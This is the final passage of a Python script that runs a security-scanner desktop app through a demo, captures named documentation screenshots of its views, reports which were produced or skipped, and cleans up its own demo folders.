        w.ai_panel._on_resources((w.ai_panel._status_seq, demo_status))
        yield delay(300)
        cap.shot("24-ai-resources.png")

        # ── done ────────────────────────────────────────────────────
        yield delay(300)

    def finish(gen_result=None):
        print("\n" + "=" * 72)
        print(f"Produced {len(cap.done)} screenshot(s) in {OUT}")
        if cap.kept:
            print(f"  kept as they were (need WebGL): {', '.join(cap.kept)}")
        missing = [n for n in sorted(set(ALL_SHOTS) - set(cap.done))]
        skipped = dict(cap.skipped)
        for name in missing:
            print(f"  missing: {name}" + (f"  — {skipped[name]}" if name in skipped else ""))
        if cap.skipped:
            print("\nSkipped with reason:")
            for name, reason in cap.skipped:
                print(f"  {name}: {reason}")
        print("=" * 72, flush=True)
        try:
            w.watch.stop()
            w.close()
        except Exception:
            pass
        cleanup()

    def cleanup():
        if os.environ.get("SENTINEL_KEEP_DEMO") == "1":
            print(f"kept demo files in {DEMO} and data in {USER_DIR}")
            return
        shutil.rmtree(DEMO, ignore_errors=True)
        shutil.rmtree(USER_DIR, ignore_errors=True)

    def runner():
        gen = flow()
        # drive() quits the app when the generator ends
        drive(app, gen)
        app.aboutToQuit.connect(finish)

    QTimer.singleShot(1500, runner)          # let the window paint once
    app.exec()


ALL_SHOTS = [ONLY_SHOT] if ONLY_SHOT else [
    "01-dashboard-zipbomb.png", "02-threats-zipbomb.png", "03-overview-disguised-exe.png",
    "04-dashboard-globe-gps.png", "05-sandbox-preview.png", "06-batch-scan.png",
    "07-history-cases.png", "08-watch-folder.png", "09-attack-matrix.png", "10-timeline.png",
    "11-similar.png", "12-ioc-graph.png", "13-report-signed.png", "14-payload-chain.png",
    "15-yara-rule.png", "16-detective.png", "17-lineage.png", "18-route.png", "19-diff.png",
    "20-mailbox.png", "24-ai-resources.png",
]


if __name__ == "__main__":
    main()
    sys.exit(0)
